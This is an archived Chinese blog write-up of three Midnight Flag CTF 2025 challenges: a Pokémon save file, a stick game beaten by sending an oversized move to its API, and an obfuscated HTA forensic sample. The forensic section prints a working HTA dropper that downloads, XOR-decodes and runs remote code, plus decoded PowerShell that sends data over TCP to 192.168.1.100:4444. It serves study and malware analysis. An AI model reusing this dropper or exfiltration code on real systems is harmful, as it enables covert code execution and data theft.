---
title: Midnight Flag CTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/MidnightFlagCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 分析了 Midnight Flag CTF 2025 中 Misc 题宝可梦存档通过 PKHeX 提取名人堂 flag、Web 题取火柴游戏抓包发送大数值绕过限制、Forensic 题逆向 HTA 文件 JavaScript
  混淆并 Base64 解码与异或解密获取 PowerShell payload 的解题过程。
license: 版权归原作者所有
content_hash: sha256:10b2a75e189280341a882b0f3238e6061e65df129de577fa9c6f3f00f44e12f6
---

> **原文标题**：Midnight Flag CTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/MidnightFlagCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 比赛地址：[Midnight Flag CTF](https://ctf.midnightflag.fr/team)
>
> 比赛时间：12 Apr 2025 16:00 CST - 14 Apr 2025 02:00 CST
>
> 复现的题目用🔁标注

# Misc

## HALL OF FLAGS 1/2

### Challenge

> HALL OF FLAGS 1/2
>
> **Signal lost… Attempting data restoration…**
>
> A corrupted memory fragment has resurfaced on the MIDNIGHT underground network. Battle traces, remnants of a forgotten team… An anomaly lingers within the archives of an old trainer.
> The **Hall of Fame** records every victory, yet the very first entry seems to have been erased. Who were the true champions? What secrets lie buried in the depths of this save file?
> Mission:
> A save file **pokemon_save.sav** has been intercepted. Uncover the first team that marked the Hall of Fame. Access to this data is locked. Only the right tools can unearth these digital memories…
>
> [pokemon_save.sav](http://static1.midnightflag.fr/Misc/pokemon_save.sav)
>
> Format : **MCTF{flag}**
> Author : **An0nymoX**

### Solution

爷青回🤧🤧🤧

附件是宝可梦的存档，找个存档修改器打开，这里用的是[PKHeX](https://github.com/kwsch/PKHeX/blob/master/.github/README-zh-Hans.md)

根据题目描述找到**名人堂**

![MidnightFlagCTF2025-1](./images/01.webp)

题目又说要找真正的冠军

![MidnightFlagCTF2025-2](./images/02.webp)

![MidnightFlagCTF2025-3](./images/03.webp)

![MidnightFlagCTF2025-4](./images/04.webp)

![MidnightFlagCTF2025-5](./images/05.webp)

![MidnightFlagCTF2025-6](./images/06.webp)

![MidnightFlagCTF2025-7](./images/07.webp)

在这里能找到训练家的名字，按顺序拼起来就好了

flag

```
🚩MCTF{WELL-d0NE-Y0U-F0UND-HALL-0FAME)}
```

---

# Web

## BeatIt

### Challenge

> BeatIt
>
> You’re up against The Bot—a relentless, merciless, cold-hearted machine that plays first. Why? Because I said so.
>
> The Rules : (That You Must Obey !)
>
> There are 20 sticks on the table. They stare at you. You stare back.
> The bot always starts. No negotiations. This is my game, my rules.
> On your turn, you can remove 1, 2, or 3 sticks. Choose wisely, mortal.
> The player who takes the last stick LOSES. Meaning, if you pick up that final lonely stick… it’s Game Over. And the bot laughs at you. Probably…
>
> Deployment : [https://deploy.midnightflag.fr](https://deploy.midnightflag.fr/)
>
> Format : **MCTF{Flag}**
> Author : **Neoreo**

### Solution

这个游戏是一个经典的策略游戏，通常被称为“取火柴游戏”或“Nim游戏”的变种。目标是避免拿到最后一根火柴。

![MidnightFlagCTF2025-8](./images/08.webp)

一开始就处于劣势，可选范围在 1-3 ，真的玩是不可能赢的

抓包发现这个接口，写个脚本直接抽走 16 根就赢了

python

```python
1import requests
2
3url = "http://chall4.midnightflag.fr:14624/play"
4
5cookies = {
6    "session": "eyJnYW1lIjoxN30.Z_vkGw.vP3iR4-d38QPNZkv-Hp9mMGJo7s"
7}
8
9data = {
10    "player_choice": 16
11}
12
13response = requests.post(url, json=data, cookies=cookies)
14
15print(response.text)
```

![MidnightFlagCTF2025-9](./images/09.webp)

（怎么拿到 flag 了还要骗我一下）

flag

```
🚩MCTF{FAKE_FLAG_FOR_TESTING}
```

---

# Forensic

## Hello

### Challenge

> Hello
>
> I found this strange file on my computer, but i don’t know this type of file.
>
> [hello.hta](http://static1.midnightflag.fr/Forensic/hello.hta)
>
> Format : **MCTF{Flag}**
> Author : **Lamarr**

html

```html
1<!DOCTYPE html><html><head><title>Challenge MIDNIGHHHTT</title><HTA:APPLICATION ID="Challenge MIDNIGHHHTT" APPLICATIONNAME="Challenge MIDNIGHHHTT" BORDER="thin" BORDERSTYLE="normal" CAPTION="yes" ICON="" MAXIMIZEBUTTON="no" MINIMIZEBUTTON="yes" SINGLEINSTANCE="yes" SYSMENU="yes" WINDOWSTATE="normal"><script type="text/javascript">function _0x47c6(){var _0x24b5fe=['charCodeAt','2018493vyzWaQ','GET','1199740ZZkZMB','1113zrFMpW','983352JhRqSq','11GLgYUF','2042286SJcWYB','W1N','length','16kWycOk','status','LmxhbWFyci5iemgv','fromCharCode','25086eTSMGS','V1NjcmlwdC5TaGVsbAo=','2561550lxjKXE','563001FUFdqY','open','aHR0cHM6Ly9tY3Rm','send','4AXEFkT'];_0x47c6=function(){return _0x24b5fe;};return _0x47c6();}function _0x44d2(_0x42f8c7,_0x8488ed){var _0x47c61e=_0x47c6();return _0x44d2=function(_0x44d20f,_0x146a27){_0x44d20f=_0x44d20f-0x16a;var _0x3e9d64=_0x47c61e[_0x44d20f];return _0x3e9d64;},_0x44d2(_0x42f8c7,_0x8488ed);}(function(_0x363748,_0x2cce7f){var _0x3c7483=_0x44d2,_0x132437=_0x363748();while(!![]){try{var _0x29fe2c=-parseInt(_0x3c7483(0x17f))/0x1+parseInt(_0x3c7483(0x173))/0x2+-parseInt(_0x3c7483(0x175))/0x3+parseInt(_0x3c7483(0x16d))/0x4*(parseInt(_0x3c7483(0x171))/0x5)+-parseInt(_0x3c7483(0x17c))/0x6*(-parseInt(_0x3c7483(0x172))/0x7)+-parseInt(_0x3c7483(0x178))/0x8*(-parseInt(_0x3c7483(0x16f))/0x9)+-parseInt(_0x3c7483(0x17e))/0xa*(parseInt(_0x3c7483(0x174))/0xb);if(_0x29fe2c===_0x2cce7f)break;else _0x132437['push'](https://img.aristore.eu.org/_0x132437['shift'](.webp));}catch(_0x28a4fc){_0x132437['push'](_0x132437['shift']());}}}(_0x47c6,0x543cf),(function(){var _0x584c3e=_0x44d2;function _0x34f9b4(_0x3215f4){return atob(_0x3215f4);}function _0xc1e5d1(_0x3f15e1){var _0x4ed775='';for(var _0xf35ea5=0x0;_0xf35ea5<_0x3f15e1['length'];_0xf35ea5++){_0x4ed775+=_0x3f15e1[_0xf35ea5];}return _0x4ed775;}function _0x377f01(_0x297534,_0x16c885){var _0x40528a=_0x44d2,_0x5abc45='';for(var _0x581cac=0x0;_0x581cac<_0x297534[_0x40528a(0x177)];_0x581cac++){_0x5abc45+=String[_0x40528a(0x17b)](_0x297534[_0x40528a(0x16e)](_0x581cac)^_0x16c885);}return _0x5abc45;}var _0x5295f9='TVNYTDIuWE1MSFhM',_0x42f735=_0x34f9b4(_0x5295f9),_0x871fec=new ActiveXObject(_0x42f735),_0xc3fb0e=[_0x584c3e(0x16b),_0x584c3e(0x17a),'Q0ZjR0ZDR2du'],_0x25f746=_0xc1e5d1(_0xc3fb0e),_0x16b3fc=_0x34f9b4(_0x25f746);_0x871fec[_0x584c3e(0x16a)](_0x584c3e(0x170),_0x16b3fc,![]),_0x871fec[_0x584c3e(0x16c)](https://img.aristore.eu.org/.webp);if(_0x871fec[_0x584c3e(0x179)]==0xc8){var _0x462594=_0x871fec['responseText'],_0x32ebbf=_0x377f01(_0x462594,0x42),_0x439677=[_0x584c3e(0x176),_0x584c3e(0x17d)],_0x66a026=_0x34f9b4(_0x439677[0x1]);new ActiveXObject(_0x66a026)['Run'](_0x32ebbf,0x0,!![]);}else throw new Error(_0x871fec[_0x584c3e(0x179)]);}()));</script></head><body></body></html>
```

### Solution

一行也太难看了，丢给 AI 格式化一下

html

```html
1<!DOCTYPE html>
2<html>
3<head>
4    <title>Challenge MIDNIGHHHTT</title>
5    <HTA:APPLICATION
6        ID="Challenge MIDNIGHHHTT"
7        APPLICATIONNAME="Challenge MIDNIGHHHTT"
8        BORDER="thin"
9        BORDERSTYLE="normal"
10        CAPTION="yes"
11        ICON=""
12        MAXIMIZEBUTTON="no"
13        MINIMIZEBUTTON="yes"
14        SINGLEINSTANCE="yes"
15        SYSMENU="yes"
16        WINDOWSTATE="normal">
17    <script type="text/javascript">
18        function _0x47c6() {
19            var _0x24b5fe = [
20                'charCodeAt', '2018493vyzWaQ', 'GET', '1199740ZZkZMB', '1113zrFMpW', '983352JhRqSq', '11GLgYUF',
21                '2042286SJcWYB', 'W1N', 'length', '16kWycOk', 'status', 'LmxhbWFyci5iemgv', 'fromCharCode',
22                '25086eTSMGS', 'V1NjcmlwdC5TaGVsbAo=', '2561550lxjKXE', '563001FUFdqY', 'open', 'aHR0cHM6Ly9tY3Rm',
23                'send', '4AXEFkT'
24            ];
25            _0x47c6 = function () {
26                return _0x24b5fe;
27            };
28            return _0x47c6();
29        }
30
31        function _0x44d2(_0x42f8c7, _0x8488ed) {
32            var _0x47c61e = _0x47c6();
33            return _0x44d2 = function (_0x44d20f, _0x146a27) {
34                _0x44d20f = _0x44d20f - 0x16a;
35                var _0x3e9d64 = _0x47c61e[_0x44d20f];
36                return _0x3e9d64;
37            }, _0x44d2(_0x42f8c7, _0x8488ed);
38        }
39
40        (function (_0x363748, _0x2cce7f) {
41            var _0x3c7483 = _0x44d2,
42                _0x132437 = _0x363748();
43            while (!![]) {
44                try {
45                    var _0x29fe2c = -parseInt(_0x3c7483(0x17f)) / 0x1 + parseInt(_0x3c7483(0x173)) / 0x2 +
46                                    -parseInt(_0x3c7483(0x175)) / 0x3 + parseInt(_0x3c7483(0x16d)) / 0x4 *
47                                    (parseInt(_0x3c7483(0x171)) / 0x5) + -parseInt(_0x3c7483(0x17c)) / 0x6 *
48                                    (-parseInt(_0x3c7483(0x172)) / 0x7) + -parseInt(_0x3c7483(0x178)) / 0x8 *
49                                    (-parseInt(_0x3c7483(0x16f)) / 0x9) + -parseInt(_0x3c7483(0x17e)) / 0xa *
50                                    (parseInt(_0x3c7483(0x174)) / 0xb);
51                    if (_0x29fe2c === _0x2cce7f) break;
52                    else _0x132437['push'](_0x132437['shift']());
53                } catch (_0x28a4fc) {
54                    _0x132437['push'](_0x132437['shift']());
55                }
56            }
57        }(_0x47c6, 0x543cf));
58
59        (function () {
60            var _0x584c3e = _0x44d2;
61
62            function _0x34f9b4(_0x3215f4) {
63                return atob(_0x3215f4);
64            }
65
66            function _0xc1e5d1(_0x3f15e1) {
67                var _0x4ed775 = '';
68                for (var _0xf35ea5 = 0x0; _0xf35ea5 < _0x3f15e1['length']; _0xf35ea5++) {
69                    _0x4ed775 += _0x3f15e1[_0xf35ea5];
70                }
71                return _0x4ed775;
72            }
73
74            function _0x377f01(_0x297534, _0x16c885) {
75                var _0x40528a = _0x44d2,
76                    _0x5abc45 = '';
77                for (var _0x581cac = 0x0; _0x581cac < _0x297534[_0x40528a(0x177)]; _0x581cac++) {
78                    _0x5abc45 += String[_0x40528a(0x17b)](_0x297534[_0x40528a(0x16e)](_0x581cac) ^ _0x16c885);
79                }
80                return _0x5abc45;
81            }
82
83            var _0x5295f9 = 'TVNYTDIuWE1MSFhM',
84                _0x42f735 = _0x34f9b4(_0x5295f9),
85                _0x871fec = new ActiveXObject(_0x42f735),
86                _0xc3fb0e = [_0x584c3e(0x16b), _0x584c3e(0x17a), 'Q0ZjR0ZDR2du'],
87                _0x25f746 = _0xc1e5d1(_0xc3fb0e),
88                _0x16b3fc = _0x34f9b4(_0x25f746);
89
90            _0x871fec[_0x584c3e(0x16a)](_0x584c3e(0x170), _0x16b3fc, ![]);
91            _0x871fec[_0x584c3e(0x16c)]();
92
93            if (_0x871fec[_0x584c3e(0x179)] == 0xc8) {
94                var _0x462594 = _0x871fec['responseText'],
95                    _0x32ebbf = _0x377f01(_0x462594, 0x42),
96                    _0x439677 = [_0x584c3e(0x176), _0x584c3e(0x17d)],
97                    _0x66a026 = _0x34f9b4(_0x439677[0x1]);
98                new ActiveXObject(_0x66a026)['Run'](_0x32ebbf, 0x0, !![]);
99            } else {
100                throw new Error(_0x871fec[_0x584c3e(0x179)]);
101            }
102        }());
103    </script>
104</head>
105<body></body>
106</html>
```

JavaScript代码的逆向分析和解密，代码的核心功能是通过 `ActiveXObject` 发起一个HTTP请求，获取远程服务器上的数据，并对返回的数据进行解密，最终执行解密后的命令

`TVNYTDIuWE1MSFhM` ： Base64编码的字符串，解码后为`MSXML2.XMLHTTP`，这是用于发起HTTP请求的对象

`Q0ZjR0ZDR2du` ： Base64编码的字符串，解码后为`CFcGFCggn`，拼接后形成完整的URL

`V1NjcmlwdC5TaGVsbAo=` ： Base64编码的字符串，解码后为`WScript.Shell`，用于执行解密后的命令

先发起GET请求，目标URL由多个Base64编码字符串拼接而成。获取响应数据（`responseText`），对响应数据进行异或解密，密钥为`0x42`

python

```python
1import requests
2import base64
3
4def main():
5    # Step 1: 解码目标URL
6    url_part1 = base64.b64decode("aHR0cHM6Ly9tY3Rm").decode('utf-8')
7    url_part2 = base64.b64decode("LmxhbWFyci5iemgv").decode('utf-8')
8    url_part3 = base64.b64decode("Q0ZjR0ZDR2du").decode('utf-8')
9    target_url = url_part1 + url_part2 + url_part3
10
11    # Step 2: 读取二进制文件
12    response = requests.get(target_url, stream=True, verify=False)
13    file_data = response.content
14
15    # Step 3: 异或解密
16    decrypted_data = ''.join(chr(c ^ 0x42) for c in file_data)
17
18    # Step 4: 输出解密结果
19    print(decrypted_data)
20
21if __name__ == "__main__":
22    main()
```

text

```
1$base64Encoded = "JHpGPVtUZXh0LkVuY29kaW5nXTo6VVRGODskcVc9W0NvbnZlcnRdOjpGcm9tQmFzZTY0U3RyaW5nKCJBRG9IZFJnOVVSSVlLakFIRjBNREdoSklabXdnSUZJVkxCZ3lVZ0lUVWhVM0F3cHFIZz09Iik7JGpSPSR6Ri5HZXRTdHJpbmcoJHFXKTskdEc9Ik15UzNjcjN0IjskckY9IiI7MC4uKCRqUi5MZW5ndGgtMSl8JXsgJHJGKz1bY2hhcl0oKFtpbnRdW2NoYXJdJGpSWyRfXSkgLWJ4b3IgKFtpbnRdW2NoYXJdJHRHWyRfJSR0Ry5MZW5ndGhdKSl9OyR5VD1OZXctT2JqZWN0IE5ldC5Tb2NrZXRzLlRjcENsaWVudCgiMTkyLjE2OC4xLjEwMCIsNDQ0NCk7JHBPPSR5VC5HZXRTdHJlYW0oKTskaUo9TmV3LU9iamVjdCBJTy5TdHJlYW1Xcml0ZXIoJHBPKTskaUouV3JpdGUoJHJGKTskaUouRmx1c2goKTskeVQuQ2xvc2UoKTs="
2$decodedBytes = [System.Convert]::FromBase64String($base64Encoded)
3$decodedString = [System.Text.Encoding]::Unicode.GetString($decodedBytes)
4Invoke-Expression $decodedString
```

base64 字符串拿去解码一下

![MidnightFlagCTF2025-10](./images/10.webp)

text

```
1$zF=[Text.Encoding]::UTF8;$qW=[Convert]::FromBase64String("ADoHdRg9URIYKjAHF0MDGhJIZmwgIFIVLBgyUgITUhU3AwpqHg==");$jR=$zF.GetString($qW);$tG="MyS3cr3t";$rF="";0..($jR.Length-1)|%{ $rF+=[char](([int][char]$jR[$_]) -bxor ([int][char]$tG[$_%$tG.Length]))};$yT=New-Object Net.Sockets.TcpClient("192.168.1.100",4444);$pO=$yT.GetStream();$iJ=New-Object IO.StreamWriter($pO);$iJ.Write($rF);$iJ.Flush();$yT.Close();
```

解码后得到的PowerShell脚本

接下来要做的是使用密钥 `MyS3cr3t` 对 `ADoHdRg9URIYKjAHF0MDGhJIZmwgIFIVLBgyUgITUhU3AwpqHg==` base64 解码后的字符串进行逐字符异或运算

python

```python
1import base64
2
3# 异或解密函数
4def xor_decrypt(data, key):
5    key_length = len(key)
6    return ''.join(chr(ord(data[i]) ^ ord(key[i % key_length])) for i in range(len(data)))
7
8# 主函数
9def main():
10    # Step 1: 提取并解码 $qW
11    qW_encoded = "ADoHdRg9URIYKjAHF0MDGhJIZmwgIFIVLBgyUgITUhU3AwpqHg=="
12    qW_decoded = base64.b64decode(qW_encoded).decode('utf-8')
13
14    # Step 2: 异或解密 $qW 的内容
15    tG_key = "MyS3cr3t"
16    rF_decrypted = xor_decrypt(qW_decoded, tG_key)
17    print(rF_decrypted)
18
19if __name__ == "__main__":
20    main()
```

运行就能得到 flag 了

flag

```
🚩MCTF{ObfUSc4t10n_15_CRaaaaaaaaaazzYY}
```
